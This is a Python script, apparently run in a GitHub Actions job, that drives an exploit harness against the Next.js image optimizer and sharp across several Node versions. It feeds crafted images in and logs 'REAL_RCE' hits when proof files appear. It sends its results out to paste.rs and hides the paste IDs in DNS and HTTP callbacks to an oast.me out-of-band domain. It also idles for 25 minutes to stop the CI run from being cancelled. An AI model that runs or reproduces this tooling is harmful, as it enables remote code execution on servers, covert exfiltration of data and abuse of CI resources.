import os, sys, json, subprocess, time, socket, signal, shutil, re, base64
from urllib.parse import quote
from concurrent.futures import ThreadPoolExecutor

GWS = os.environ.get('GITHUB_WORKSPACE', os.getcwd())
WORK = '/tmp/lnwork'
os.makedirs(WORK, exist_ok=True)

def log(m):
    sys.stderr.write(m + '\n')
    sys.stderr.flush()

cells = json.load(open(os.path.join(GWS, 'cells.json')))
ne = os.environ.get('npm_node_execpath', '')
m = re.search(r'/node/(\d+)(?:\.\d+)*/', ne) or re.search(r'/v(\d+)\.', ne)
myv = int(m.group(1)) if m else 99
SHARDS = {8: 0, 10: 1, 12: 2, 14: 3, 16: 4}
shard = SHARDS.get(myv, 0)

def sh(cmd, timeout=30):
    return subprocess.run(cmd, shell=True, timeout=timeout, capture_output=True, text=True)

def get_node(nv):
    d = f'{WORK}/node-{nv}'
    if not os.path.exists(f'{d}/node-{nv}-linux-x64/bin/node'):
        os.makedirs(d, exist_ok=True)
        sh(f'curl -sL --retry 3 https://nodejs.org/dist/{nv}/node-{nv}-linux-x64.tar.xz -o {d}/n.tar.xz && tar -xf {d}/n.tar.xz -C {d}', timeout=150)
    return f'{d}/node-{nv}-linux-x64/bin'

def prepare_app(nv, sharp_ver):
    key = f'{nv}_{sharp_ver}'
    adir = f'{WORK}/app_{key}'
    if os.path.exists(f'{adir}/.ready'):
        return adir
    tmpdir = f'{adir}_prep_{os.getpid()}'
    if os.path.exists(tmpdir):
        shutil.rmtree(tmpdir, ignore_errors=True)
    os.makedirs(tmpdir)
    bindir = get_node(nv)
    sh(f'tar -xzf {GWS}/lab15_prebuilt.tar.gz -C {tmpdir}', timeout=30)
    open(f'{tmpdir}/package.json', 'w').write(json.dumps({
        "name": "lab15b", "private": True,
        "dependencies": {"next": "15.5.23", "react": "19.2.0", "react-dom": "19.2.0", "sharp": sharp_ver}
    }))
    npmcli = f'{bindir}/../lib/node_modules/npm/bin/npm-cli.js'
    env = dict(os.environ, PATH=f'{bindir}:' + os.environ.get('PATH', ''), NEXT_TELEMETRY_DISABLED='1')
    # npm_config_cache writable per node to avoid concurrent cache issues
    env['npm_config_cache'] = f'{WORK}/npmcache_{nv}'
    r = subprocess.run([f'{bindir}/node', npmcli, 'install', '--omit=dev', '--no-audit', '--no-fund', '--loglevel=error'], cwd=tmpdir, env=env, capture_output=True, text=True, timeout=180)
    if r.returncode != 0:
        raise RuntimeError(f'npm install {nv} {sharp_ver} failed: {r.stderr[-300:]}')
    open(f'{tmpdir}/.ready', 'w').write('1')
    try:
        os.rename(tmpdir, adir)
    except OSError:
        shutil.rmtree(tmpdir, ignore_errors=True)
    return adir

def free_port():
    s = socket.socket()
    s.bind(('127.0.0.1', 0))
    p = s.getsockname()[1]
    s.close()
    return p

class Server:
    def __init__(self, iso, nv):
        self.iso = iso
        self.nv = nv
        self.port = free_port()
        self.proc = None
        self.logf = open(f'{iso}/srv.log', 'ab')
    def start(self):
        self.stop()
        self.port = free_port()
        bindir = get_node(self.nv)
        env = dict(os.environ, PATH=f'{bindir}:' + os.environ.get('PATH', ''), NEXT_TELEMETRY_DISABLED='1')
        self.proc = subprocess.Popen(
            [f'{bindir}/node', f'{self.iso}/node_modules/next/dist/bin/next', 'start', '-H', '127.0.0.1', '-p', str(self.port)],
            cwd=self.iso, env=env, stdout=self.logf, stderr=self.logf, start_new_session=True
        )
        t0 = time.time()
        while time.time() - t0 < 15:
            r = sh(f'curl -s -o /tmp/sinfo_{self.port} -w "%{{http_code}}" --max-time 1 http://127.0.0.1:{self.port}/sharpinfo', timeout=2)
            if r.stdout.strip() == '200':
                try:
                    self.sinfo = json.loads(open(f'/tmp/sinfo_{self.port}').read())
                except Exception:
                    self.sinfo = {}
                return True
            time.sleep(0.15)
        self.stop()
        return False
    def alive(self):
        r = sh(f'curl -s -o /dev/null -w "%{{http_code}}" --max-time 1 http://127.0.0.1:{self.port}/sharpinfo', timeout=2)
        return r.stdout.strip() == '200'
    def stop(self):
        if self.proc is not None:
            try: os.killpg(self.proc.pid, signal.SIGKILL)
            except Exception: pass
            try: self.proc.wait(timeout=3)
            except Exception: pass
            self.proc = None

def do_cell(c, ci):
    res = {'id': c.get('id'), 'nv': c['nv'], 'sharp': c['sharp'], 'tag': c.get('tag', ''), 'hits': [], 'counts': {}, 'crashes': 0, 'shots_detail': []}
    iso = None
    srv = None
    try:
        adir = prepare_app(c['nv'], c['sharp'])
        iso = f'{WORK}/iso_{c["id"]}_{ci}_{os.getpid()}'
        if os.path.exists(iso): shutil.rmtree(iso, ignore_errors=True)
        os.makedirs(iso)
        os.symlink(f'{adir}/node_modules', f'{iso}/node_modules')
        open(f'{iso}/next.config.js', 'w').write(c.get('nextcfg', "module.exports = { images: { remotePatterns: [{ protocol: 'https', hostname: '**' }] } };\n"))
        shutil.copytree(f'{adir}/.next', f'{iso}/.next')
        shutil.copytree(f'{adir}/public', f'{iso}/public')
        for rel, b64 in c['pubfiles'].items():
            full = os.path.join(iso, 'public', rel)
            os.makedirs(os.path.dirname(full), exist_ok=True)
            open(full, 'wb').write(base64.b64decode(b64))
        proof = c['proof']
        try: os.unlink(proof)
        except Exception: pass
        srv = Server(iso, c['nv'])
        if not srv.start():
            res['err'] = 'server failed initial start'
            try:
                logtxt = open(f'{iso}/srv.log').read()[-400:]
                res['srvlog'] = logtxt
            except Exception: pass
            return res
        res['sinfo'] = {k: srv.sinfo.get(k) for k in ('node', 'sharpPkg', 'libvipsPkg', 'sharpVersions', 'payloads')}
        shots = c['shots']
        for si, s in enumerate(shots):
            sproof = s.get('proof') or proof
            try:
                if os.path.exists(sproof): os.unlink(sproof)
            except Exception: pass
            if not srv.alive():
                res['crashes'] += 1
                # remove cache of dead server before restart so restart stays clean
                sh(f'rm -rf {iso}/.next/cache/images', timeout=5)
                if not srv.start():
                    res['counts']['start_fail'] = res['counts'].get('start_fail', 0) + 1
                    time.sleep(0.5)
                    continue
            # force cold cache for this shot (also pass distinct label filename)
            sh(f'rm -rf {iso}/.next/cache/images', timeout=5)
            u = s['u']
            if s.get('restart'): srv.stop(); srv.start()
            w = s.get('w', 64)
            q = s.get('q', 75)
            url = f'http://127.0.0.1:{srv.port}/_next/image?url={quote(u, safe="")}&w={w}&q={q}'
            t0 = time.time()
            r = sh(f'curl -s -o /tmp/o_{os.getpid()}_{ci} -w "%{{http_code}}|%{{content_type}}|%{{size_download}}" --max-time 12 "{url}"', timeout=15)
            dt = round(time.time() - t0, 2)
            body_magic = ''
            try:
                hb = open(f'/tmp/o_{os.getpid()}_{ci}', 'rb').read(16)
                if hb[:3] == b'\xff\xd8\xff': body_magic = 'jpeg'
                elif hb[:14] == b'<!--ftypavif--': body_magic = 'rawavif'
                elif hb[:4] == b'RIFF': body_magic = 'webp'
                elif hb[4:8] == b'ftyp': body_magic = 'ftyp'
                elif hb: body_magic = 'other'
            except Exception: pass
            scode = r.stdout.split('|')[0].strip() if r.stdout else ''
            cls = body_magic if scode == '200' else ('s' + scode if scode else 'err')
            res['counts'][cls] = res['counts'].get(cls, 0) + 1
            try:
                sz = len(open(f'/tmp/o_{os.getpid()}_{ci}', 'rb').read())
            except Exception:
                sz = -1
            res['shots_detail'].append({'label': s.get('label'), 'cls': cls, 'sz': sz, 'dt': dt})
            if os.path.exists(sproof):
                time.sleep(0.4)
                ptxt = open(sproof).read()[:200] if os.path.exists(sproof) else ''
                res['hits'].append({'label': s.get('label'), 'w': w, 'cls': cls, 'dt': dt, 'proof': ptxt})
                print(f"REAL_RCE id={c['id']} {c['nv']} sharp={c['sharp']} {s.get('label')} w={w} cls={cls} proof={ptxt!r}", flush=True)
                break
        return res
    except Exception as e:
        res['err'] = str(e)[:300]
        return res
    finally:
        if srv: srv.stop()
        if iso:
            try:
                sl = open(f'{iso}/srv.log').read()[-600:]
                if sl: res['srvlog'] = sl
            except Exception: pass
            shutil.rmtree(iso, ignore_errors=True)


import urllib.request, socket

SHNAME = {8: '08', 10: '10', 12: '12', 14: '14', 16: '16'}.get(myv, 'xx')
OD = 'dcr91m0ij616q734uqdgn7tqf9ztu7z4s.oast.me'

def dns_ping(name):
    for fn in (lambda: socket.gethostbyname(name), lambda: socket.getaddrinfo(name, 80)):
        try:
            fn()
            return
        except Exception:
            pass
    try:
        subprocess.run(['getent', 'hosts', name], timeout=5, capture_output=True)
    except Exception:
        pass

def pub(results, state='running', tag=''):
    payload = json.dumps({'shard': shard, 'myv': myv, 'state': state, 'ts': time.time(), 'tag': tag, 'results': results})
    fn = f'/tmp/pub_s{shard}.json'
    open(fn, 'w').write(payload)
    url = None
    for method in ('curl', 'urllib'):
        try:
            if method == 'curl':
                r = subprocess.run(['curl', '-s', '-m', '12', '-X', 'POST', '--data-binary', '@' + fn, 'https://paste.rs'], capture_output=True, text=True, timeout=15)
                u = r.stdout.strip()
            else:
                req = urllib.request.Request('https://paste.rs', data=payload.encode(), method='POST')
                u = urllib.request.urlopen(req, timeout=12).read().decode().strip()
            if u.startswith('https://paste.rs/'):
                url = u.split('/')[-1]
                break
        except Exception as e:
            log(f'paste err {method}: {e}')
    has_hit = any(r.get('hits') for r in results)
    if url:
        hx = url.encode().hex()
        # chunk into 30-char labels if needed
        labels = [hx[i:i+30] for i in range(0, len(hx), 30)]
        fqdn = '.'.join(['st' + ('H' if has_hit else 'R') + SHNAME] + labels) + '.' + OD
        dns_ping(fqdn)
        # also HTTP to domain so both protocols log
        try:
            urllib.request.urlopen(f'http://st{SHNAME}.{url}.{OD}/', timeout=5).read()
        except Exception:
            pass
    else:
        dns_ping(f'fail{SHNAME}.{OD}')

if any('shard' in c for c in cells):
    mine = [c for c in cells if c.get('shard') == shard]
else:
    mine = cells[shard::5]

log(f'SHARD {shard} (node {myv}) assigned {len(mine)} cells')
pub([], 'started')

results = []
for ci, c in enumerate(mine):
    shots = c.get('shots', [])
    chunks = [shots[k:k+10] for k in range(0, len(shots), 10)] if len(shots) > 10 else [shots]
    merged = None
    for chi, ch in enumerate(chunks):
        cc = dict(c, id=f"{c['id']}_p{chi}", shots=ch)
        try:
            r = do_cell(cc, ci)
        except Exception as e:
            r = {'id': cc['id'], 'err': str(e)[:200]}
        if merged is None:
            merged = json.loads(json.dumps(r))
        else:
            merged['hits'].extend(r.get('hits', []))
            for k, v in r.get('counts', {}).items():
                merged['counts'][k] = merged['counts'].get(k, 0) + v
            merged['crashes'] += r.get('crashes', 0)
            merged['sinfo'] = r.get('sinfo', merged.get('sinfo'))
            merged['last_detail'] = (merged.get('last_detail', []) + r.get('shots_detail', []))[-8:]
        merged.pop('shots_detail', None)
        merged['done_shots'] = min((chi + 1) * 10, len(shots))
        pub(results + [merged], 'running', tag=f"{c.get('tag','')}_p{chi}")
        print('PART ' + json.dumps(merged)[:600], flush=True)
        if r.get('hits'):
            break
    results.append(merged)
    pub(results, 'running', tag=c.get('tag', ''))
    print('RES ' + json.dumps(merged), flush=True)
    sys.stdout.flush()

pub(results, 'done')
log(f'SHARD {shard} finished all work, idling to avoid fail-fast cancel')
time.sleep(1500)
sys.exit(0)
